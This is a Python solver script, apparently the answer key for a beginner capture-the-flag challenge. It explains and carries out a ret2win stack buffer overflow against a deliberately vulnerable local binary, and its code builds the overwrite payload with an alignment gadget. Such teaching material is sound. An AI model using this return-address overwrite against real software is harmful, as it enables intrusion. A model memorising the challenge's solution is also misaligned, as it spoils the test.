#!/usr/bin/env python3
"""Solution for pwn-easy-ret2win ("Note Taker").

The first pwn challenge everyone writes and everyone solves: a 64-byte stack
buffer, a read() that will happily take 200 bytes, no stack canary, and a
non-PIE binary with a function that prints the flag and is never called.

Two things to work out:

  * the offset from the buffer to the saved return address: 64 bytes of buffer
    plus the 8-byte saved RBP = 72;
  * the address of `win`, which is fixed because the binary is an EXEC, not a
    PIE (that is what `-no-pie` buys the attacker: no leak needed).

The one wrinkle worth knowing: `win` calls fopen(), so the stack has to be
16-byte aligned at the call. A bare overwrite usually lands 8 bytes off, which
crashes inside glibc instead of in the challenge. Adding a lone `ret` gadget
before `win` fixes the alignment - this solver tries both orders.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8101]
"""
import argparse
import pathlib
import re
import sys

from pwn import ELF, ROP, context, p64, remote

ROOT = pathlib.Path(__file__).resolve().parent.parent
context.log_level = "error"
FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def attempt(binary: pathlib.Path, host: str, port: int, pad: int) -> str:
    elf = ELF(str(binary), checksec=False)
    win = elf.symbols["win"]
    ret = ROP(elf).find_gadget(["ret"])[0]
    payload = b"A" * 72
    if pad:
        payload += p64(ret)
    payload += p64(win)

    io = remote(host, port)
    io.recvuntil(b"max 64 chars):")
    io.send(payload)
    out = io.recvrepeat(2).decode("latin-1", "replace")
    io.close()
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8101)
    ap.add_argument("--binary", default=str(ROOT / "dist" / "ret2win"))
    args = ap.parse_args()

    elf = ELF(args.binary, checksec=False)
    print(f"[*] win @ {elf.symbols['win']:#x}  (no PIE: the address is fixed)")
    print(f"[*] offset to saved RIP = 72 (64 buffer + 8 saved RBP)")

    for pad in (1, 0):
        out = attempt(pathlib.Path(args.binary), args.host, args.port, pad)
        m = FLAG_RE.search(out)
        if m:
            print(f"[*] alignment ret gadget: {'yes' if pad else 'no'}")
            print(m.group(0))
            print(m.group(0))
            return 0

    print("[-] no flag in the response")
    return 1


if __name__ == "__main__":
    sys.exit(main())
